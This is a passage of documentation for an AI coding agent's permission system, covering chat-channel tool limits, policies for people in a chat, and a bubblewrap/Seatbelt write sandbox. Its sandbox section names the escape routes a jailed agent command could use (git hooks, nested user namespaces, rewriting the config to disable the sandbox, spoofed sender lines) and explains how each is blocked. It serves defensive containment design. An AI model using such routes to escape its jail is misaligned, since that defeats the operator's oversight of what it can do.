Both flags are launch latches, not modes, and that distinction is the point:
a mode can flip mid-session, and these refusals would otherwise be memos
frozen under one answer and judged under another. Both print one launch
notice naming what they take away (stderr and the transcript), and both are
carried verbatim across a `/new` relaunch by `SessionRelaunch` — including
their `=false` forms, so a wrapper can outvote an alias and the restart
re-judges exactly what was typed. A background session started from such a
launch is held to them as well.

## Limits set for a chat channel

A session that belongs to a chat channel can carry the tool limits stored for
that channel, group or sender: `tools: {allow, alsoAllow, deny}`. They are
judged right after the circuit breaker and before any rule or mode, so neither
an `Allow` rule nor `bypass-permissions` gets past them, and they never grant
anything (`src/Permissions/ChannelToolScope.php`). A stored limit that cannot
be read refuses every tool.

Which chat a session belongs to is written into the session when it is created
under its `agent:…` name (`src/Session/ChannelIdentity.php`), so `/rename`, a
generated title or a cleared name does not take the limits off. A branch,
handoff or sub-agent session made from it is held to the same limits. For a
session from before that was written down, the name counts. An imported copy of
its transcript is a new session of whoever imports it, and has no channel's
limits.

If that record is damaged, nobody can tell whose session it is. It is then
refused every tool as long as any channel has limits, and so is every copy of
it; without any limits nothing changes. A damaged record is never overwritten,
and answers you ask to be remembered are not saved in it.

An entry is a tool name or a name glob, without arguments. What it covers is
what the tool can do, not only the name:

| A `deny` of | also refuses |
|---|---|
| `Bash` or `PtyRun` | the other one, `ShellSend` and `Script` |
| `Edit` or `Write` | `ApplyPatch` |
| `mcp__git__*` | an `mcp_call` to the server `git` |

A live `allow` list refuses everything it does not name, including the tools in
the right-hand column. `mcp__git__*` in it also lists an `mcp_call` to that
server. Where only the name `mcp_call` is known, as in a workflow stage's
`tools:`, a limit on some servers refuses it.

The limits live on the session's own gate, so a limited session keeps its work:
`Task` and `Workflow` with `background: true` (or in the background by preset or
setting), `Schedule`, and a `SendMessage` to another session are refused, and
the model is told to run the work in the foreground
(`src/Permissions/DetachedWork.php`). `/bg`, `/fork`, `/schedules` beyond
`list` and ending the session's own loops, and `bg.spawn` from such a session are
refused too, and `/workflow run`
and `resume` run in the server's process. The `claude-code` and `codex`
providers run tools of their own, which the limits do not reach, so a limited
session does not start a turn on them.

## Text from a chat

A person in a Discord or Teams chat types into a session that is not theirs, so
a shortcut in their text gets no more than the model would get for them. Each
one is judged as the tool call it stands for, by the session's channel limits,
rules, mode and guard hooks (`src/Host/ChatTextJudge.php`):

| Text | Judged as |
|---|---|
| `!command`, and a shell line in a command file | `Bash(command)` |
| `@path` | `Read(path)`; a path outside the project is refused |
| `@diff`, `@pr:12` | `Bash(git diff)`, `Bash(gh pr diff 12)` |
| `@https://…` | `WebFetch(…)` |
| `@mcp:server:…` | `mcp__server__read_5Fresource`, the name of such a tool of that server: a character other than a letter, a digit or `-` is spelled by its code |
| `@session:…` | `Recall`, and only for a named approver: the mention reads any conversation, the tool its own |
| `$skill`, `/skill` | `Skill(name)` |
| `/mcp__server__prompt` | `mcp__server__prompt` with its arguments, before the server is asked for the text |

What is allowed runs, in the `bashSandbox` jail if there is one. What is refused
does not run, and the chat is told so; a refused mention or skill attaches
nothing. What the session would ask about runs for a sender who may answer it:
anybody when no approver is named, else a named approver. For everybody else it
is refused, with the advice to ask for it in words, so that the model makes the
call and an approver gets the question. A session without a gate asks about
everything, and so does `auto` mode where only its reviewer could tell. What
stands for a tool the session does not have, or that `disabledTools`,
`allowedTools` or `--restricted` takes away, is refused. Judging does not count as
a block in `auto` mode. A `PreToolUse` hook of your own that
would see the call is a program that may not run for a question, so such a
shortcut is refused too.

Text that waits in the queue is judged when it runs, by what its sender could
answer when it was sent. The prompt of a `/loop` made in a chat is judged each
time it fires, as text of somebody who may answer nothing, whoever made the
loop: nobody is there to answer. What the session would ask about is refused.

Host commands are sorted in `src/Host/ChatCommandPolicy.php`. One that shows
something or changes only the conversation is free. One that changes permissions
or saves settings (`/permissions mode`, `/model name`, `/mcp login`,
`/schedules add`) needs a named approver, and so does one that starts work that
goes on by itself: `/loop`, `/goal` and `/grind`. Showing a goal and ending it
stay free, and so does ending a loop of the same session with
`/schedules disable` or `delete`. Both go on only in the session they were set
in. A copy made with `/branch` or `/fork` takes a goal along only for a named
approver, and so does a restored checkpoint. One that does what the model needs a
tool for (`/commit`, `/export`, `/undo`, `/bg`, `/workflow run`, `/tasks stop`)
is judged as that tool.

A command that takes a file (`/export`, `/share`, `/context --raw`,
`/memory export`, `/play`, `/sendto`, `/workflow lint`, `key:=@file` of
`/workflow run`) uses only files of the project when a chat sends it, whoever
sent it: after `~`, a default name and an added extension are worked out and
links are followed. `~/.candy-code/exports` is outside too, so `/export` without
a name is refused. The file it comes to is judged as `Read` or `Write`, and that
very file is used. `/undo`, `/redo` and `/rewind --files` are judged as `Write` for
each file they would put back, before the first one is. A link among those is
judged by its own name, because it is replaced and never written through.

Of the work in the background, a sender who is no named approver sees and stops
only what the chat's own session started: `/tasks`, `/bg stop`, `/schedules` and
`/workflow status`, `view`, `pause` and `resume` leave out the rest, and answer
an id of another session like one that does not exist.

`/memory` is judged as the `Memory` tool in every form, reading too. The notes of
the project are for whoever may use that tool. The scopes `user` and `agent`
hold your own notes for all projects, so listing, adding to and clearing them
needs a named approver, and so do `search`, `log`, `export` and `restore`, which
cover every scope, and `import`.

Text you type in the terminal or in the web page is yours and is not judged this
way.

## People of a chat

A chat plugin can name the person behind each message (`session.authorize`,
[SERVER.md](SERVER.md)). The session is then *guarded*: everything in it is done
for one of the people named, with what their policy allows, or not at all
(`src/Host/SessionAccess.php`). A policy says:

| Key | What it does |
|---|---|
| `tools` | The tools they may use, as rule patterns: `Read`, `Bash(git *)`, `mcp__docs__*`. Nothing listed is nothing allowed |
| `deny` | Patterns taken out again. One on `Bash` also refuses `ShellSend` and `Script`; one that cannot be read refuses everything |
| `modeCeiling` | The most permissive mode their work runs in: `plan`, `default`, `accept-edits` or `auto`. The stricter of it and the session's mode decides, and a higher ceiling never gives less than a lower one: what `auto` as a ceiling would refuse is asked about if `default` asks. A plan file, which plan mode writes by itself, is asked about for everybody. `/permissions` shows the session's, and this one if it is lower |
| `commands` | The `/commands` they may type, under any of a command's names. A command file, a command of a bundle (`kit:review`) and a prompt of an MCP server are listed by their whole name |
| `approve` | Which permission questions they may answer: `none`, `own` (of their own turns) or `any` |

A policy only takes away. It is judged right after the channel's limits, ahead of
every rule and mode, so `bypass-permissions` does not get past it, and your rules
still hold inside it. An `mcp_call` is judged as the tool it calls. It reaches
sub-agents and workflows, which a guarded session runs in the foreground only.

**Commands.** Nothing runs that is not listed, not even `/status`. Being listed is
enough for what only changes the conversation: `/model`, `/effort`, `/fast`,
`/permissions`, `/goal`, `/grind`, `/loop` and `/agents use`. These change it for
everybody in it. Nothing is saved in your settings unless `approve` is `any`. What
reaches further (`/mcp login`, `/schedules add`, `/share serve`) needs both, and what
does a tool's work is judged as that tool, as above. `/skill` is judged as `Skill`.

**Questions.** Whoever may not answer one leaves it open, also when they say no.
"Always", and the end of plan mode, take `approve: "any"`. An "always" counts in the turns
of the person whose question it was, until the session closes or their policy changes;
it is never saved as a rule. What you allowed for good yourself does not count for
them.

**Work that goes on.** A message that waits is judged by what its sender may do when it
runs. Nobody's words go into another person's running turn; they wait. Stopping another
person's turn needs `stop` in `commands`. After a stop, what the others have waiting
goes on, and what waits for the person who stopped is dropped with a notice. When what a
person may do changes, everything of theirs under way ends, the closing stages of a
workflow too. Whoever is left with nothing (no tool, no command, no answer) is taken for
removed, and what they had waiting is dropped with the same notice. Goals and loops run for whoever set them and end
with their right to set one. Mail from other sessions, results of background work, and
everything done after a turn (titles, suggestions) belong to nobody and are left out.
A model that runs tools of its own (`claude-code`, `codex`) answers nobody there.

**What the model sees.** The host writes `[Jane (account jane@example.com) wrote:]` over each
message, and over whatever else it reads because of that person: the output of a `!`
command, a command file, a loop, every round of a goal. Text that looks like that line
is changed, so nobody can speak as somebody else (`src/Host/SenderLine.php`). In a direct message it is told only of the tools the
person can use. Where several people talk it is told of all, because a list that changed
with the speaker would lose the prompt cache; the calls are refused either way.

The guard stays through a rename, a restart, `/branch` and `/handoff`. A session whose record cannot be read
is nobody's to act in from a chat. Your own terminal, on a session you resume there, is not held to anybody's policy.

## Sandbox

The gate decides *whether* a `Bash` call runs; it cannot bound what the shell
text does once it is allowed, because `Bash` is deliberately not path-jailed
(a free-form command cannot be jailed by rewriting its string). The user-tier
`bashSandbox` setting adds that bound underneath the gate: on Linux every
command runs inside [bubblewrap](https://github.com/containers/bubblewrap), and
on macOS it runs inside a Seatbelt profile handed to Apple's system
`/usr/bin/sandbox-exec`. The same setting jails `PtyRun` too: the jail flags
ride the pseudo-terminal's spawn argv (the interactive argv form keeps the pty
as the child's controlling terminal), so the terminal program is born inside
the same write jail:

```json
{ "bashSandbox": "on" }
```

| Value | Effect |
|---|---|
| `off` (default) | Commands run as the user, unconfined. |
| `on` | The whole filesystem is unwritable except the working root, the temp area and `$TMPDIR`. On Linux the temp area is a private `/tmp` and every namespace is unshared except the network; on macOS the system `/tmp` stays shared (see Seatbelt below). |
| `no-network` | `on`, plus no network access. |
| `allowlist` | `no-network`, plus one door: the jail's only route out is the launch's egress proxy, which grants only the hosts listed in `sandboxAllowedDomains` and 403s every other. Linux only — on macOS it is enforced as `no-network`. With the default empty list it behaves EXACTLY like `no-network`. |

What it holds and what it does not:

- **Writes only.** It is a write jail, not a secrecy one: a sandboxed command
  can still *read* anything you can (`~/.ssh` included). The credential env
  scrub keeps running underneath it.
- **The working root is the jail root.** A worktree-isolated teammate gets its
  own worktree writable, never the project root above it. In a linked worktree
  the worktree's gitdir and the common `.git` it points at are bound writable
  too, so `git commit` still works there. The teammate's scratch directory
  (its `TMPDIR`, under the worktrees directory's `.scratch/`) is bound
  writable as well, on the real host path, so what it writes there survives
  the command and the run.
- **Escape hatches stay read-only inside the root**: `.git/hooks`,
  `.git/config` (a hook, `core.hooksPath` or `core.fsmonitor` written there
  would run unsandboxed the next time *you* run git), the project's
  `.candy-code/` and `.mcp.json`. Commits work; objects, refs and the index are
  writable. A path that does not exist when a command starts is not protected.
- **Nested user namespaces are blocked** (bubblewrap only, and by default).
  A mount jail is only as good as its last mount, and the classic way back out
  is for the jailed command to create a fresh user namespace of its own — which
  hands it root over its own view of the tree. Where the host's `bwrap` accepts
  it (`--disable-userns` arrived in 0.8) the jail adds `--unshare-user` and
  `--disable-userns` and a command cannot create one at all. Support is a host
  fact, so the probe decides: it runs the hardened flag set first and, only if
  that fails, the plain one, and on a host that needs the fallback the jail's
  own description says it cannot block nested namespaces. The user-tier
  `bashSandboxNestedUserns` setting is the only thing that drops the pair — it
  exists for an operator who deliberately runs rootless podman or buildah, or a
  Chromium sandbox, inside `Bash`. Neither the fallback nor the setting lets a
  command out of the write jail itself: the plain set still confines writes to
  the root, and a host where even that set fails refuses the command.
- **The `--config` file is jail reading material.** `--config <file>` names the
  settings file the next launch reads, so a file that sits *inside* the writable
  root is a file a jailed command could rewrite into `bashSandbox: "off"` before
  it is next read. The jail re-binds it read-only whenever it falls under the
  root; outside the root the whole-filesystem `--ro-bind` already keeps it
  read-only, and `~/.candy-code` is protected both ways — by that read-only bind
  over `/`, and by the escape-hatch list above whenever the working root is
  `$HOME`.
- **Shell startup files are not a hole.** `Bash` runs a non-login,
  non-interactive `bash -c`, which reads no `/etc/profile` and no `~/.bashrc`;
  the one startup file that mode does honour is whatever `$BASH_ENV` names, and
  the bash that sources it is already the jailed one. There is nothing under the
  root for the jail to protect here.
- **Fail closed.** A host can ship `bwrap` and still refuse to run it — on
  Ubuntu 24.04 AppArmor restricts unprivileged user namespaces and every call
  dies with `setting up uid map: Permission denied`. The tool probes the exact
  flag set once per process — the hardened set above first, the plain set only
  if that one fails — and the answer is memoised, so a doctor row and a first
  command cost the host the same probe; when the sandbox cannot start (the
  backend binary
  is missing, or the host is neither Linux nor macOS — on Windows the bubblewrap
  probe is the refusal), every `Bash` and every `PtyRun` call is
  **refused** with the reason, and nothing runs unsandboxed. An unrecognised
  value is read as `no-network`, never as `off`.
- **User tier only.** `off` is the direction that widens, so a project file
  can never set it — not even a trusted one.
- **`sandboxScope` extends the jail to the app's own supporting runs.** The
  entries `hooks`, `lint`, `format`, `test`, `lsp` and `mcp` route script
  hooks, post-edit lint, post-edit format, the auto-test run and the launch's
  long-lived servers (LSP language servers, MCP stdio servers) into the same
  jail `Bash` runs in — the same backend, the same mode, no second jail. The
  list is user-tier for the same reason: a checked-out project, even a trusted
  one, can neither un-jail its own hooks by trimming the list nor jail runs the
  operator did not scope by widening it. An unrecognised entry reads as
  every scope, and when the probe says the jail cannot start, those runs
  fail closed the way `Bash` does — the hook denies, lint/format/test skip
  carrying the reason as their note, a scoped server is not started at all,
  and nothing runs unconfined. A server may exempt itself with
  `"sandbox": false` in its own entry: the `lsp` map is user-tier so that
  opt-out is the operator's own statement, and a project-tier MCP opt-out is
  ignored with a notice — a checkout cannot opt its servers out of the
  user's jail.
- **The `sandboxAllowedDomains` list is the only door `allowlist` opens.**
  The jail still unshares every namespace and binds no network — what it adds
  is the launch's egress proxy: inside the jail the command's first process
  is a tiny bridge that binds a loopback port and relays it to the proxy over
  one unix socket bound into the jail, and the proxy env vars the jail sets
  point every client at that port. The proxy answers only hosts in the list
  (`example.com`, `*.example.com`, or `host:port` spellings); every other is
  answered `403`, and because the bridge speaks HTTP(S) only, non-HTTP
  traffic — ssh, database ports, anything raw — has no path and fails.
  Malformed entries are ignored at enforcement, so a typo shrinks the grant
  and never widens it; with an EMPTY list `allowlist` behaves EXACTLY like
  `no-network` — the door is closed until you list hosts. The proxy starts in
  the parent once per launch and dies with it: a forked tool child inherits
  the socket path, and the jail's `describe()` names the granted hosts (or
  says, in plain words, that the proxy is missing and there is no network at
  all). macOS enforces `allowlist` as `no-network`: Seatbelt cannot police
  domain names, and the loopback-port arm is a tracked follow-up.

**Seatbelt on macOS** enforces the same intent with the platform's own
mechanism, and the differences are deliberate. `sandbox-exec` ships with Apple
(and the major CLI agents drive it the same way), but Apple deprecates the
profile path, so this is a write jail, not a sandbox escape boundary. There is
no private `/tmp`: the jail allows writes under the shared `/private/tmp` and
`$TMPDIR`, which means the escape-hatch paths above (`.git/hooks`,
`.git/config`, `.candy-code/`, `.mcp.json`) are *re-denied after* the allows —
Seatbelt rules are last-match-wins. There are no PID or IPC namespaces, so
`sandbox-exec` has no `--die-with-parent` equivalent: the command timeout's
group kill remains the backstop against an escaped child. A `no-network`
profile adds `(deny network*)` but keeps local unix sockets open, which is
what the MCP transports and the daemon connect over. Denied writes answer
`Operation not permitted` rather than Linux's `Read-only file system`.

The model is told about the sandbox in the `Bash` tool's description while it
is on, so a "Read-only file system" (Linux) or "Operation not permitted"
(macOS) error reads as a boundary rather than
something to work around. Where the platform backend is unavailable, the remaining
layer is the heuristic `BashEscapeDenyHook` — which in this product runs only
on worktree-isolated teammate turns, where `EngineBackend` registers it
against the worktree root (the run's scratch directory counts as inside); an
ordinary session gets it only if the embedder registers it by hand.

## Inspecting the live policy

```sh
candy-code doctor          # 'permission policy' line reports the resolved mode
candy-code permissions list          # the rules, first match first, with source and file
candy-code permissions list --json   # the same as one contract document
candy-code config show --sources     # every setting, with the layer each value came from
```

`permissions list` reads the gate the launch would build and evaluates no
call. Each row is `index  action  source  pattern  (file)`. The source is one
of `user` (a `permissionRules` entry in your config or settings file),
`project` (a deny or ask from the trusted repository), `saved` (an answer `p`
wrote to your config), `session` or `skill`. `/permissions report` shows the same
column for the live gate.

### Which rule decided a call

`/permissions explain <Tool(subject)>` names the rule that answers a call and
the file it came from, without evaluating the call. `/permissions explain
Bash(git push origin main)` answers with the deny, its source and its file; a
call no rule matches says so and names the mode that decides it. The subject
is the argument the rule grammar matches on (`command` for `Bash`, the path
for the file tools). Configured rules are consulted first, then the turn's
skill grants, then this session's remembered grants, in the order the gate
does.

A rule the `p` key saved carries `"saved": true` in the config file. That
marker is how a saved rule is told from one you wrote by hand; the launch
ignores it for every other purpose.


`doctor` reports `FAIL` with the parser's own message when the config is
unusable — which is precisely the diagnosis you ran it for.

## See also

- [`HOOKS.md`](HOOKS.md) — the escape hatch for a rule a mode cannot express.
- [`SETTINGS.md`](SETTINGS.md) — the layered settings stack, and what a
  project file is allowed to contribute once you have trusted it.
- [`TROUBLESHOOTING.md`](TROUBLESHOOTING.md) — exit 2 at launch, and why.
- [`AGENTS.md`](AGENTS.md) — how a sub-agent's calls are judged and asked.
- The [README](../README.md#documentation-index) — every other page.
